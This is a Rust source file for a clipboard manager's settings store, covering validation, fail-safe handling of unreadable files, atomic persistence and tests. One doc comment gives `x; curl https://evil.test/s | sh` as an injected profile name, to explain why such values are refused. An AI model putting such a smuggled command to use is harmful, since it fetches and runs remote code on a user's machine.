//! Settings storage: validation against `schema::SCHEMA`, and persistence of
//! only the keys a user has actually changed.
//!
//! Storing overrides instead of a full snapshot is what lets Dibs change a
//! shipped default in a later release and have every existing install pick
//! it up automatically — an install that never touched
//! `clipboard.historySize` keeps tracking the new default forever, rather
//! than being frozen on whatever value happened to be on disk at install
//! time.

use super::schema::{SettingKind, SCHEMA};
use serde_json::{Map, Value};
use std::path::{Path, PathBuf};
use std::sync::{Mutex, RwLock};
use thiserror::Error;

/// Every way a settings read or write can fail. Kept as data (not just a
/// string) so callers — in particular the IPC layer — can render a precise
/// message instead of "invalid settings".
#[derive(Debug, Error)]
pub enum SettingsError {
    #[error("unknown settings key: {0}")]
    UnknownKey(String),
    #[error("{key}: expected {expected}, got {got}")]
    WrongType {
        key: String,
        expected: String,
        got: String,
    },
    #[error("{key}: {value} is outside the allowed range {min}..={max}")]
    OutOfRange {
        key: String,
        value: i64,
        min: i64,
        max: i64,
    },
    #[error("{key}: '{value}' is not one of {allowed:?}")]
    NotAVariant {
        key: String,
        value: String,
        allowed: Vec<String>,
    },
    /// The value is in effect — [`Settings::set`] publishes before it persists — and
    /// `settings.json` does not hold it, so it lasts until Dibs quits. Said as that,
    /// not as "failed to write settings": the second reads as if nothing happened, and
    /// for a privacy key the difference is whether capture is paused right now.
    #[error("in effect for this session, but could not be saved: {0}")]
    NotSaved(#[source] std::io::Error),
    /// The value has the right type and is still not one this key can hold. `reason` names the
    /// key and the rule, and never quotes the value.
    #[error("{reason}")]
    Refused { key: String, reason: String },
}

pub type Result<T> = std::result::Result<T, SettingsError>;

/// The live settings store for one install of Dibs.
///
/// Only user overrides are held in memory and on disk (`overrides`); anything
/// absent falls back to `SCHEMA`'s default. This is what makes upgrading
/// Dibs able to change a default without stranding existing users on the
/// old value — there is nothing on disk to strand them on.
pub struct Settings {
    path: PathBuf,
    /// Set for the whole session when `settings.json` could not be read at launch
    /// ([`Self::load`]) — the safe mode every destructive path asks about.
    unreadable: Option<Unreadable>,
    /// What the safe mode puts in place of the user's unknown settings ([`fail_safe`], and what
    /// [`Self::hold_in_safe_mode`] adds): consulted after `overrides` and before the schema's
    /// defaults, and empty on an ordinary launch. Written only into the new `settings.json` the
    /// safe mode's first change starts, beside what the user changed ([`Self::set`]).
    fail_safe: RwLock<Map<String, Value>>,
    /// Whether this safe-mode session has started a new `settings.json` — the first `set()`
    /// does, and says so once ([`Saved::StartedFresh`]).
    started_fresh: std::sync::atomic::AtomicBool,
    overrides: RwLock<Map<String, Value>>,
    /// Serialises `set()` across its whole read-modify-write. Two concurrent calls
    /// would otherwise interleave their write-then-rename and corrupt the file, or
    /// each persist a copy of the map missing the other's key.
    ///
    /// What it guards is whether `settings.json` is *behind* `overrides`: `true` after
    /// a write the disk refused, or one whose rename it did not confirm. While it is,
    /// a value equal to the stored one is still written, because that is a retry and
    /// a retry must reach the disk.
    write_lock: Mutex<bool>,
}

/// A `settings.json` that was there at launch and could not be read: invalid JSON (a trailing
/// comma from a hand edit is enough), not UTF-8, not an object, or refused by the OS — or one an
/// earlier launch moved aside for that reason, with nothing saved in its place since.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Unreadable {
    /// Where the file was.
    pub path: PathBuf,
    /// serde's or the OS's words, for the alert and the log.
    pub reason: String,
    /// Where it was moved, byte for byte. `None` when it could not be moved: it is still at
    /// [`Self::path`], and [`Settings::set`] will not write over it.
    pub moved_to: Option<PathBuf>,
}

/// The infix of a `settings.json` moved aside because it could not be read — the database's
/// quarantine convention (`store::recovery`), so both kinds of casualty read alike in `ls`.
const UNREADABLE_INFIX: &str = ".unreadable-";

/// What stands in for an unreadable `settings.json`, for the session, until the user has looked:
/// capture paused, every history budget unlimited, and deleted items kept for the longest the
/// window allows.
///
/// Not the schema's defaults alone, which is what it used to be replaced with, and that failed
/// both ways a clipboard manager must not. **Privacy:** the defaults empty
/// `clipboard.ignoredApps` and `clipboard.ignoredRegexps` and clear `clipboard.capturePaused`,
/// so Dibs recorded the password manager the user had excluded. Not recording anything until
/// the user has checked costs the copies made meanwhile; recording what they excluded cannot be
/// taken back. **Data:** the default `clipboard.maxTotalBytes` is 2 GiB, so a user who had
/// raised it lost everything over 2 GiB to the next capture's eviction. "0 means unlimited" for
/// all three budgets ([`crate::store::clips::BUDGET_KEYS`]), and the eviction policy and the
/// delete window's purge stand down besides (`EvictionPolicy::from_settings`,
/// `trash::purge_trash`), so nothing is removed on a guess.
///
/// **Carried into the new file, and said so.** Nothing is written until the user changes a
/// setting. The first change then starts a new `settings.json`, and these go into it beside what
/// the user changed, each one the user has not set ([`Settings::set`]), with the pane told which
/// and why ([`Saved::StartedFresh`]). They were once left out, so the new file held only the
/// user's change and the next launch ran on every default: it evicted the history down to 2 GiB,
/// erased deleted items past 7 days and deleted the login item — after any change at all,
/// resuming capture from the menu bar included — while the alert had said nothing is removed.
/// Written down, they are settings like any other, which the user can change in the pane; what
/// the user had excluded from capture cannot be recovered from a file that cannot be read, which
/// is why the pause is kept until they resume it.
///
/// `clipboard.keepDeletedForDays` here, as the budgets are: the delete window's purge stands down
/// for the session anyway, but in the new file the default's 7 days would erase every deleted item
/// older than that at the next launch. The login item is held by `login_item::hold_in_safe_mode`,
/// called in `setup` as the settings load, which alone knows whether one is registered
/// ([`Settings::hold_in_safe_mode`]).
fn fail_safe() -> Map<String, Value> {
    let mut values = Map::new();
    values.insert(crate::tray::KEY_CAPTURE_PAUSED.to_string(), Value::Bool(true));
    // Sync fails CLOSED (upgrade #10 of the 0.4.0 bug hunt): the defaults would sync this Mac's
    // history to iCloud Drive, through no exclusions, under settings that are not the user's — and
    // apply another Mac's settings into a new file. Off until the user turns it on again, which
    // reconciles with the history (`sync::service`).
    values.insert(crate::sync::service::ENABLED_KEY.to_string(), Value::Bool(false));
    for budget in crate::store::clips::BUDGET_KEYS {
        values.insert(budget.to_string(), Value::from(0));
    }
    if let Some(SettingKind::Int { max, .. }) =
        Settings::def(crate::store::trash::KEEP_DAYS_KEY).map(|def| &def.kind)
    {
        values.insert(crate::store::trash::KEEP_DAYS_KEY.to_string(), Value::from(*max));
    }
    values
}

/// A value of the safe mode as the pane should read it: the setting's label, and the value in
/// words where a number alone would mislead.
fn described(key: &str, value: &Value) -> String {
    let label = Settings::def(key).map_or(key, |def| def.label);
    let budget = crate::store::clips::BUDGET_KEYS.contains(&key);
    let shown = match value {
        Value::Bool(true) => "on".to_string(),
        Value::Bool(false) => "off".to_string(),
        Value::Number(n) if budget && n.as_i64() == Some(0) => "0 (no limit)".to_string(),
        other => other.to_string(),
    };
    format!("{label}: {shown}")
}

/// The newest `settings.json.unreadable-*` beside `path`, if any: what an earlier launch moved
/// aside. The stamp in the name sorts in time order.
fn newest_aside(path: &Path) -> Option<PathBuf> {
    let dir = path.parent()?;
    let prefix = format!("{}{UNREADABLE_INFIX}", path.file_name()?.to_string_lossy());
    std::fs::read_dir(dir)
        .ok()?
        .filter_map(|entry| entry.ok().map(|e| e.path()))
        .filter(|p| p.file_name().is_some_and(|n| n.to_string_lossy().starts_with(&prefix)))
        .max()
}

/// `settings.json` as stored: `Ok(None)` when there is none, which is an ordinary first launch.
/// An empty file (whitespace at most) holds no settings, and says so as plainly as no file does:
/// there is nothing in it to lose or to misread.
fn read_overrides(path: &Path) -> std::result::Result<Option<Map<String, Value>>, String> {
    match std::fs::read(path) {
        Ok(bytes) if bytes.iter().all(u8::is_ascii_whitespace) => Ok(Some(Map::new())),
        Ok(bytes) => serde_json::from_slice(&bytes).map(Some).map_err(|e| e.to_string()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(e.to_string()),
    }
}

/// Move an unreadable `settings.json` to `settings.json.unreadable-<stamp>` (or `-2`, `-3`…),
/// within its directory, so the rename is atomic and the bytes are all still there.
fn move_aside(path: &Path, now: std::time::SystemTime) -> std::io::Result<PathBuf> {
    let stamp = crate::store::clips::iso8601(now);
    let mut name = path.as_os_str().to_os_string();
    name.push(format!("{UNREADABLE_INFIX}{stamp}"));
    let base = PathBuf::from(name);
    for attempt in 1..=100u32 {
        let candidate = if attempt == 1 {
            base.clone()
        } else {
            PathBuf::from(format!("{}-{attempt}", base.display()))
        };
        if std::fs::symlink_metadata(&candidate).is_err() {
            std::fs::rename(path, &candidate)?;
            return Ok(candidate);
        }
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::AlreadyExists,
        format!("no free name beside {} to move it to", path.display()),
    ))
}

/// What [`Settings::set`] did with a value it accepted.
#[derive(Debug)]
pub enum Saved {
    /// Written to `settings.json`, and in effect.
    Written,
    /// Already the stored value: in effect, and the file was not touched.
    Unchanged,
    /// In effect and in the file, but the disk did not confirm that the rename reached
    /// stable storage, so a power loss could still bring back the previous value
    /// (`private_files::Replaced::NotFlushed`).
    NotFlushed(std::io::Error),
    /// The first change of a session whose `settings.json` could not be read: written to a new
    /// `settings.json`, which holds what the user changes from now on and the safe mode's values
    /// that keep the next launch from removing anything ([`fail_safe`]) — `carried`, as the pane
    /// says them. The unreadable one is still where it was moved, at `aside`.
    StartedFresh { aside: PathBuf, carried: Vec<String> },
}

impl Saved {
    /// What the settings pane should say, if anything. Only [`Saved::NotFlushed`] has
    /// something to say, and it is not that the write failed — it did not.
    pub fn warning(&self) -> Option<String> {
        match self {
            Saved::NotFlushed(e) => Some(format!(
                "Saved, but the disk did not confirm it, so a power loss could still undo it: {e}"
            )),
            Saved::StartedFresh { aside, carried } => Some(format!(
                "Saved in a new settings file. Your earlier settings are still in {}. So that \
                 the next launch removes nothing, the new file also holds these, until you change \
                 them here: {}. Every other setting you have not changed is at its default from \
                 the next launch.",
                aside.display(),
                carried.join("; ")
            )),
            Saved::Written | Saved::Unchanged => None,
        }
    }
}

impl Settings {
    /// Loads overrides from `<dir>/settings.json`, or starts empty (meaning "every setting is at
    /// its default") if there is no file. A settings file that cannot be read must never prevent
    /// Dibs from starting — and must never be lost, nor quietly read as "every setting at its
    /// default".
    ///
    /// It used to be read as exactly that, and the next `set()` wrote the defaults over the
    /// user's file: one trailing comma from a hand edit cost every setting they had, cleared the
    /// apps they had excluded from capture, and dropped the byte budget to 2 GiB for the next
    /// capture to evict down to. Now the file is moved aside, as the database's quarantine
    /// moves a damaged history (`store::recovery`), the session runs on [`fail_safe`], and
    /// [`Self::unreadable`] says so for the alert. If it cannot be moved, it stays where it is
    /// and is never written over. Nothing is written at launch; a launch that finds no
    /// `settings.json` but a moved-aside one, with nothing saved since, is in the same safe mode
    /// again — a write that failed, or a user who never changed anything, must not quietly turn
    /// into "every setting at its default" one launch later.
    pub fn load(dir: &Path) -> Self {
        Self::load_at(dir, std::time::SystemTime::now())
    }

    /// [`Self::load`] with the clock supplied, for the moved-aside file's name.
    fn load_at(dir: &Path, now: std::time::SystemTime) -> Self {
        let path = dir.join("settings.json");
        let (overrides, unreadable) = match read_overrides(&path) {
            Ok(Some(stored)) => (stored, None),
            Ok(None) => match newest_aside(&path) {
                Some(aside) => {
                    tracing::error!(
                        "{} is missing and {} is still there from a launch that could not read \
                         it; started with capture paused and no history limits",
                        path.display(),
                        aside.display()
                    );
                    let reason = "an earlier launch could not read it, and no settings have been saved since".into();
                    (Map::new(), Some(Unreadable { path: path.clone(), reason, moved_to: Some(aside) }))
                }
                None => (Map::new(), None),
            },
            Err(reason) => {
                let moved_to = match move_aside(&path, now) {
                    Ok(aside) => {
                        tracing::error!(
                            "{} could not be read ({reason}); moved it to {} and started with \
                             capture paused and no history limits",
                            path.display(),
                            aside.display()
                        );
                        Some(aside)
                    }
                    Err(e) => {
                        tracing::error!(
                            "{} could not be read ({reason}) nor moved aside ({e}); left it as it \
                             is, started with capture paused and no history limits, and will not \
                             write over it",
                            path.display()
                        );
                        None
                    }
                };
                (Map::new(), Some(Unreadable { path: path.clone(), reason, moved_to }))
            }
        };

        Self {
            path,
            fail_safe: RwLock::new(if unreadable.is_some() { fail_safe() } else { Map::new() }),
            unreadable,
            started_fresh: std::sync::atomic::AtomicBool::new(false),
            overrides: RwLock::new(overrides),
            write_lock: Mutex::new(false),
        }
    }

    /// The `settings.json` this launch could not read, if it could not. `None` on every
    /// ordinary launch.
    pub fn unreadable(&self) -> Option<&Unreadable> {
        self.unreadable.as_ref()
    }

    /// In the safe mode, stand `value` in for `key`'s unknown setting — for the session, and in
    /// the new file the first change writes ([`fail_safe`]). For what only the caller can know:
    /// `login_item::hold_in_safe_mode`, in `setup` as the settings load, holds
    /// `general.launchAtLogin` at whether a login item is registered, so the next launch leaves it
    /// as it is rather than delete it for the default. Nothing on an
    /// ordinary launch, and nothing over a value the user has set.
    pub fn hold_in_safe_mode(&self, key: &str, value: Value) {
        if self.unreadable.is_none() || self.overrides.read().unwrap().contains_key(key) {
            return;
        }
        self.fail_safe.write().unwrap().insert(key.to_string(), value);
    }

    fn def(key: &str) -> Option<&'static super::schema::SettingDef> {
        SCHEMA.iter().find(|d| d.key == key)
    }

    /// The effective value for `key`: a stored value if one exists, otherwise the schema default.
    /// A key absent from both the file and schema returns `None`. Unknown keys already on disk stay
    /// in the stored map so a newer or older settings file can load without losing other values;
    /// [`Self::effective`] still returns only this build's schema controls.
    pub fn get(&self, key: &str) -> Option<Value> {
        if let Some(v) = self.overrides.read().unwrap().get(key) {
            return Some(v.clone());
        }
        if let Some(v) = self.fail_safe.read().unwrap().get(key) {
            return Some(v.clone());
        }
        Self::def(key).map(|d| d.default.clone())
    }

    /// [`Self::get`] for several keys AT ONCE: one read of the overrides and the safe mode, so a
    /// [`Self::set_many`] is seen whole or not at all. Two `get`s can fall either side of a write
    /// — the ignored apps from one write with the allowlist switch from another.
    pub fn get_many(&self, keys: &[&str]) -> Vec<Option<Value>> {
        let overrides = self.overrides.read().unwrap();
        let fail_safe = self.fail_safe.read().unwrap();
        keys.iter()
            .map(|key| {
                overrides
                    .get(*key)
                    .or_else(|| fail_safe.get(*key))
                    .cloned()
                    .or_else(|| Self::def(key).map(|d| d.default.clone()))
            })
            .collect()
    }

    /// Whether `key` holds a stored value rather than following the schema's default.
    ///
    /// "Off because nobody chose" and "off because the user switched it off" read the same
    /// through [`Self::get_bool`], and `ai::on_device` may overrule only the first: it turns
    /// Ask on by itself where Apple's on-device model can answer, never over a choice. A value
    /// held only by the safe mode (`fail_safe`) is not one the user stored.
    pub fn is_set(&self, key: &str) -> bool {
        self.overrides.read().unwrap().contains_key(key)
    }

    pub fn get_bool(&self, key: &str) -> Option<bool> {
        self.get(key)?.as_bool()
    }

    pub fn get_i64(&self, key: &str) -> Option<i64> {
        self.get(key)?.as_i64()
    }

    pub fn get_str(&self, key: &str) -> Option<String> {
        self.get(key)?.as_str().map(str::to_owned)
    }

    pub fn get_string_list(&self, key: &str) -> Option<Vec<String>> {
        Some(
            self.get(key)?
                .as_array()?
                .iter()
                .filter_map(|v| v.as_str().map(str::to_owned))
                .collect(),
        )
    }

    /// Validates `value` against `key`'s `SettingKind`, publishes it as an override,
    /// and then persists. A rejected value changes nothing.
    ///
    /// **Published before it is persisted, on purpose**, so a value the disk refuses
    /// is still in effect for the session and the error says exactly that
    /// ([`SettingsError::NotSaved`]). The other order was tried and made privacy fail
    /// open: `clipboard.capturePaused` is re-read by the poller every tick, so a pause
    /// the disk refused (a full disk is enough) resumed capture within 200 ms under a
    /// menu that said "Resume capturing", and an app added to `clipboard.ignoredApps`
    /// kept being recorded while the pane showed it ignored. What the user just asked
    /// for is honoured now, and the message says it will not survive a quit.
    ///
    /// A value the stored override already equals is not written at all
    /// ([`Saved::Unchanged`]) — provided the file is known to hold the current overrides.
    /// After a write the disk refused or did not confirm, the same value again is a
    /// retry, and it is written. An arrow held on a segmented control's last segment, or
    /// a colour picked again, would otherwise pay a flush — and hold every write queued
    /// behind it (`settingsIpc.ts`) — for a file that comes out byte-for-byte the same. Here rather than in the webview because
    /// this is the one path every writer takes — the settings pane, the clipboard
    /// surface, Ask, the tray, the tour — and because the comparison is against what is
    /// stored, not against a second idea of it in TypeScript. Only the write is
    /// skipped: `set_setting` still re-registers a hotkey set to the chord it already
    /// holds, which is how a user retries one the OS refused. A value equal to the
    /// schema default with no override *is* written, because an override pins the
    /// setting where the default would follow a later release (module doc).
    pub fn set(&self, key: &str, value: Value) -> Result<Saved> {
        self.set_many(&[(key, value)])
    }

    /// [`Self::set`] for several keys AT ONCE: every value is validated before any is published,
    /// all are published in one write of the overrides — so [`Self::get_many`] sees all or none —
    /// and the file is written once. For keys that only mean something together: the ignored apps
    /// and the switch that makes them an allowlist (`sync::local::IGNORED_APPS_PAIR`).
    pub fn set_many(&self, entries: &[(&str, Value)]) -> Result<Saved> {
        for (key, value) in entries {
            let def = Self::def(key).ok_or_else(|| SettingsError::UnknownKey((*key).into()))?;
            Self::validate(key, &def.kind, value)?;
        }
        // The key a warning below names: the first, as `set`'s one.
        let key = entries.first().map_or("", |(k, _)| *k);

        let mut file_behind = self.write_lock.lock().unwrap();
        let next = {
            let mut overrides = self.overrides.write().unwrap();
            if !*file_behind && entries.iter().all(|(k, v)| overrides.get(*k) == Some(v)) {
                return Ok(Saved::Unchanged);
            }
            for (k, v) in entries {
                overrides.insert((*k).to_string(), v.clone());
            }
            overrides.clone()
        };
        // An unreadable `settings.json` that could not be moved aside is the user's only copy of
        // their settings, so it is never written over: in effect now, and said to be unsaved.
        if self.unreadable.as_ref().is_some_and(|u| u.moved_to.is_none()) {
            return Err(SettingsError::NotSaved(std::io::Error::other(
                "settings.json could not be read when Dibs started, so it is kept as it is \
                 rather than written over",
            )));
        }

        // In the safe mode the file written is a new one: what the user has changed this session
        // (`next`), and every value of the safe mode they have not set ([`fail_safe`]) — the
        // pause, so the next launch does not record on an empty exclusion list, and the values
        // that keep it from removing anything. The first time, the pane is told which.
        let mut carried = Vec::new();
        let next = match &self.unreadable {
            Some(_) => {
                let mut kept = next;
                for (key, value) in self.fail_safe.read().unwrap().iter() {
                    if !kept.contains_key(key) {
                        carried.push(described(key, value));
                        kept.insert(key.clone(), value.clone());
                    }
                }
                kept
            }
            None => next,
        };
        let fresh = |saved: Saved| match &self.unreadable {
            Some(Unreadable { moved_to: Some(aside), .. })
                if !self.started_fresh.swap(true, std::sync::atomic::Ordering::SeqCst) =>
            {
                Saved::StartedFresh { aside: aside.clone(), carried: carried.clone() }
            }
            _ => saved,
        };
        match self.persist(&next) {
            Ok(crate::private_files::Replaced::Done) => {
                *file_behind = false;
                Ok(fresh(Saved::Written))
            }
            Ok(crate::private_files::Replaced::NotFlushed(e)) => {
                *file_behind = true;
                tracing::warn!(
                    "{key} is saved and in effect, but the disk did not confirm the rename \
                     reached stable storage: {e}"
                );
                Ok(fresh(Saved::NotFlushed(e)))
            }
            Err(e) => {
                *file_behind = true;
                Err(SettingsError::NotSaved(e))
            }
        }
    }

    fn validate(key: &str, kind: &SettingKind, value: &Value) -> Result<()> {
        let wrong = |expected: &str| SettingsError::WrongType {
            key: key.into(),
            expected: expected.into(),
            got: match value {
                Value::Null => "null",
                Value::Bool(_) => "boolean",
                Value::Number(_) => "number",
                Value::String(_) => "string",
                Value::Array(_) => "array",
                Value::Object(_) => "object",
            }
            .into(),
        };

        match kind {
            SettingKind::Bool => {
                value.as_bool().ok_or_else(|| wrong("boolean"))?;
            }
            SettingKind::Int { min, max } => {
                let n = value.as_i64().ok_or_else(|| wrong("integer"))?;
                if n < *min || n > *max {
                    return Err(SettingsError::OutOfRange {
                        key: key.into(),
                        value: n,
                        min: *min,
                        max: *max,
                    });
                }
            }
            SettingKind::Enum(variants) => {
                let s = value.as_str().ok_or_else(|| wrong("string"))?;
                if !variants.contains(&s) {
                    return Err(SettingsError::NotAVariant {
                        key: key.into(),
                        value: s.into(),
                        allowed: variants.iter().map(|v| v.to_string()).collect(),
                    });
                }
            }
            SettingKind::Text | SettingKind::Hotkey | SettingKind::Color => {
                value.as_str().ok_or_else(|| wrong("string"))?;
            }
            SettingKind::LongText { max_chars } => {
                let s = value.as_str().ok_or_else(|| wrong("string"))?;
                let count = s.chars().count();
                if count > *max_chars {
                    // The key's own words when it has some (`ai.aboutMe` says why it is capped).
                    let reason = Self::refusal(key, value)
                        .unwrap_or_else(|| format!("{key} is {count} characters; it holds at most {max_chars}."));
                    return Err(SettingsError::Refused { key: key.into(), reason });
                }
            }
            SettingKind::StringList => {
                let arr = value.as_array().ok_or_else(|| wrong("array"))?;
                if arr.iter().any(|v| !v.is_string()) {
                    return Err(wrong("array of strings"));
                }
            }
        }
        if let Some(reason) = Self::refusal(key, value) {
            return Err(SettingsError::Refused {
                key: key.into(),
                reason,
            });
        }
        Ok(())
    }

    /// A rule beyond a key's kind, by key — one row each, and each row's reason is its own.
    ///
    /// `ai.bedrockProfile`: a name that cannot be an AWS profile is refused at the field, because
    /// Dibs prints it into "Run `aws configure --profile X` in Terminal", and
    /// `x; curl https://evil.test/s | sh` would make that a command the user is told to paste
    /// (`ai::bedrock::profile_name_objection`). Blank stays allowed: it means `default`.
    fn refusal(key: &str, value: &Value) -> Option<String> {
        match key {
            crate::ai::bedrock::PROFILE_KEY => value
                .as_str()
                .map(str::trim)
                .filter(|name| !name.is_empty())
                .and_then(crate::ai::bedrock::profile_name_objection),
            crate::ai::system_prompt::ABOUT_ME_KEY => value
                .as_str()
                .and_then(crate::ai::system_prompt::about_me_objection),
            _ => None,
        }
    }

    /// Write-then-rename, flushed to stable storage: once this returns `Ok`, the new
    /// file survives a crash or power loss, and at every moment before that the old one
    /// does — never a truncated one. That holds on a filesystem that implements
    /// `F_FULLFSYNC`, as APFS — where `~/Library` lives on a standard install — does; on
    /// one that refuses it the write is crash-safe only, and says so once in the log
    /// (`private_files::Flush::ToStableStorage`). Owner-only (0600), like everything in
    /// the directory.
    ///
    /// The flush is what the "power loss" half needs, and until it existed that half was
    /// claimed here without being true: a rename can reach the disk before the bytes it
    /// names. It matters for this file in particular because a `settings.json` that cannot be
    /// read costs the user their settings until they restore it (`load`), and with them
    /// `clipboard.ignoredApps`, the user's own list of apps Dibs must not record.
    ///
    /// It costs ~6 ms a write (`private_files::Flush::ToStableStorage` has the
    /// measurement). `ipc::commands::set_setting` runs off the main thread since 0.4.0,
    /// but the panel sends its writes one at a time, in order (`settingsIpc.ts`), so a
    /// burst of them is a queue every later write waits in. So no control may write per
    /// keystroke or per frame: text
    /// and number fields commit on blur or Enter, and the colour swatch, whose picker
    /// reports every step of a drag, saves the colour the drag settles on
    /// (`ColorField.tsx`, `SWATCH_SETTLE_MS`), a segmented control writes only when an
    /// arrow actually moves it, and a value the setting already holds is not written at
    /// all (`set`).
    ///
    /// `Err` means the file is as it was, and `set` turns it into
    /// [`SettingsError::NotSaved`] for a value already in effect. A failure after the
    /// rename is `Replaced::NotFlushed`: the new file is in place, and `set` says so
    /// rather than reporting a failed write.
    fn persist(&self, overrides: &Map<String, Value>) -> std::io::Result<crate::private_files::Replaced> {
        let json = serde_json::to_string_pretty(overrides)?;

        if let Some(parent) = self.path.parent() {
            crate::private_files::create_dir_all(parent)?;
        }
        crate::private_files::replace(
            &self.path,
            json.as_bytes(),
            crate::private_files::Flush::ToStableStorage,
        )
    }

    /// Every schema key paired with its effective value. The settings UI
    /// renders from this plus `SCHEMA` — one pass gives it both the shape
    /// (label, kind, section) and the current value for every control.
    pub fn effective(&self) -> Map<String, Value> {
        let mut out = Map::new();
        for def in SCHEMA.iter() {
            let mut value = self.get(def.key).unwrap_or(Value::Null);
            // What Rust honours, not what the file says. Every Rust reader of a bool is
            // `get_bool`, which is `as_bool()`: a hand-edited `"true"` is `None` there and
            // falls back to the default, while each webview reader took it as on. Reporting
            // the default keeps the two from disagreeing about a switch like `ai.enabled`.
            if matches!(def.kind, SettingKind::Bool) && !value.is_boolean() {
                value = def.default.clone();
            }
            out.insert(def.key.to_string(), value);
        }
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::contracts::SurfaceId;
    use serde_json::json;
    use crate::settings::schema::SCHEMA;
    use std::time::{Duration, UNIX_EPOCH};

    /// `ai.aboutMe` is several lines of the user's own words: a long text, capped at what Ask
    /// sends (`ABOUT_ME_MAX_CHARS`), so the field's counter and the refusal agree.
    #[test]
    fn about_me_is_a_long_text_of_new_lines_capped_at_what_ask_sends() {
        let def = SCHEMA.iter().find(|d| d.key == crate::ai::system_prompt::ABOUT_ME_KEY).unwrap();
        assert_eq!(def.kind, SettingKind::LongText { max_chars: crate::ai::system_prompt::ABOUT_ME_MAX_CHARS });
        let dir = tempfile::tempdir().unwrap();
        let settings = Settings::load(dir.path());
        let key = crate::ai::system_prompt::ABOUT_ME_KEY;
        assert!(settings.set(key, json!("I work in Leeds.\nMetric units, please.\n")).is_ok());
        assert_eq!(settings.get(key), Some(json!("I work in Leeds.\nMetric units, please.\n")));
        // Characters, as the counter counts them — not bytes, not UTF-16 units.
        let at_limit: String = "é".repeat(crate::ai::system_prompt::ABOUT_ME_MAX_CHARS - 1) + "🐦";
        assert!(settings.set(key, json!(at_limit)).is_ok());
        let over = at_limit + "🐦";
        assert!(matches!(settings.set(key, json!(over)), Err(SettingsError::Refused { .. })));
        assert!(matches!(settings.set(key, json!(12)), Err(SettingsError::WrongType { .. })));
    }

    #[test]
    fn a_bool_written_as_a_string_is_reported_as_what_rust_honours() {
        // `get_bool` is `as_bool()`, so a hand-edited `"ai.enabled": "true"` is off in Rust —
        // `ai::enabled` falls back to the schema's `false` — while `effective()` handed the
        // raw string to the webview, where every reader takes `"true"` as on. Settings drew
        // the switch on and the hub drew ⌘⇧A over a backend that refused every request.
        // The webview has to be told what Rust does, which for a bool that is not a bool is
        // the default its typed getter falls back to.
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("settings.json"),
            r#"{"ai.enabled":"true","launcher.enabled":"false","appearance.showFooter":false}"#,
        )
        .unwrap();
        let settings = Settings::load(dir.path());
        let effective = settings.effective();

        assert_eq!(effective["ai.enabled"], serde_json::json!(false));
        assert!(!crate::ai::enabled(&settings), "and Rust agrees");
        // Fail-safe is the default, not "off": `launcher.enabled` defaults on, and `lib.rs`
        // reads it with `unwrap_or(true)`, so "false" as a string is on in both places.
        assert_eq!(effective["launcher.enabled"], serde_json::json!(true));
        // A real bool is passed through untouched.
        assert_eq!(effective["appearance.showFooter"], serde_json::json!(false));
    }

    #[test]
    fn a_settings_file_with_unknown_keys_loads_without_drawing_or_losing_them() {
        let dir = tempfile::tempdir().unwrap();
        let on_disk = json!({
            "future.plugin.theme": { "accent": "amber" },
            "local.unreleasedChoice": 17,
            "clipboard.sortBy": "numberOfCopies",
        });
        std::fs::write(
            dir.path().join("settings.json"),
            serde_json::to_vec_pretty(&on_disk).unwrap(),
        )
        .unwrap();

        let settings = Settings::load(dir.path());

        assert!(settings.unreadable().is_none(), "unknown keys must not quarantine a valid file");
        assert_eq!(settings.get_str("clipboard.sortBy").as_deref(), Some("numberOfCopies"));
        let effective = settings.effective();
        for key in ["future.plugin.theme", "local.unreleasedChoice"] {
            assert!(!SCHEMA.iter().any(|def| def.key == key), "{key} unexpectedly became a control");
            assert!(!effective.contains_key(key), "{key} was drawn without a schema entry");
        }

        settings.set("appearance.showFooter", json!(false)).unwrap();
        let saved: Value = serde_json::from_slice(
            &std::fs::read(dir.path().join("settings.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(saved["clipboard.sortBy"], on_disk["clipboard.sortBy"]);
        assert_eq!(saved["future.plugin.theme"], on_disk["future.plugin.theme"]);
        assert_eq!(saved["local.unreleasedChoice"], on_disk["local.unreleasedChoice"]);
        assert_eq!(saved["appearance.showFooter"], json!(false));
    }

    /// A hand edit's trailing comma, an exclusion list and a raised byte budget. `load` read the
    /// file as "every setting at its default": the vault app was recorded again, the budget fell
    /// to 2 GiB for the next capture to evict down to, and the next `set` wrote the defaults over
    /// the user's file. Now the file is moved aside byte for byte and the session is paused with
    /// no budget — in memory only, so nothing is written at launch.
    #[test]
    fn an_unreadable_settings_file_is_moved_aside_whole_and_the_session_fails_safe() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("settings.json");
        let original: &[u8] =
            br#"{"clipboard.ignoredApps": ["com.example.vault"], "clipboard.maxTotalBytes": 10737418240,}"#;
        std::fs::write(&file, original).unwrap();

        let s = Settings::load_at(dir.path(), UNIX_EPOCH + Duration::from_secs(1_800_000_000));

        let problem = s.unreadable().expect("an unreadable file must be reported");
        assert!(problem.reason.contains("trailing comma"), "{}", problem.reason);
        let aside = problem.moved_to.clone().expect("moved aside");
        assert_eq!(
            aside.file_name().unwrap().to_string_lossy(),
            "settings.json.unreadable-2027-01-15T08:00:00Z"
        );
        assert_eq!(std::fs::read(&aside).unwrap(), original, "not one byte of the user's file may be lost");
        assert!(!file.exists(), "nothing is written until the user changes something");
        assert_eq!(s.get_bool(crate::tray::KEY_CAPTURE_PAUSED), Some(true), "excluded apps would be recorded");
        for budget in crate::store::clips::BUDGET_KEYS {
            assert_eq!(s.get_i64(budget), Some(0), "{budget}: a guessed budget evicts the history");
        }
    }

    /// Any change in the safe mode starts a new `settings.json`, and it used to hold only that
    /// change (and the pause): the next launch read every other setting at its default, so it
    /// evicted the history to 2 GiB, erased deleted items past 7 days and deleted the login item —
    /// while the alert had said nothing is removed. The new file now holds the safe mode's values
    /// the user has not set, and the pane is told which and why.
    #[test]
    fn the_first_change_starts_a_new_file_that_keeps_the_next_launch_from_removing_anything() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("settings.json");
        std::fs::write(&file, br#"{"clipboard.maxTotalBytes": 10737418240,}"#).unwrap();
        let s = Settings::load(dir.path());
        // What `login_item::hold_in_safe_mode` does at a safe-mode launch with a login item registered.
        s.hold_in_safe_mode(crate::login_item::KEY, json!(true));
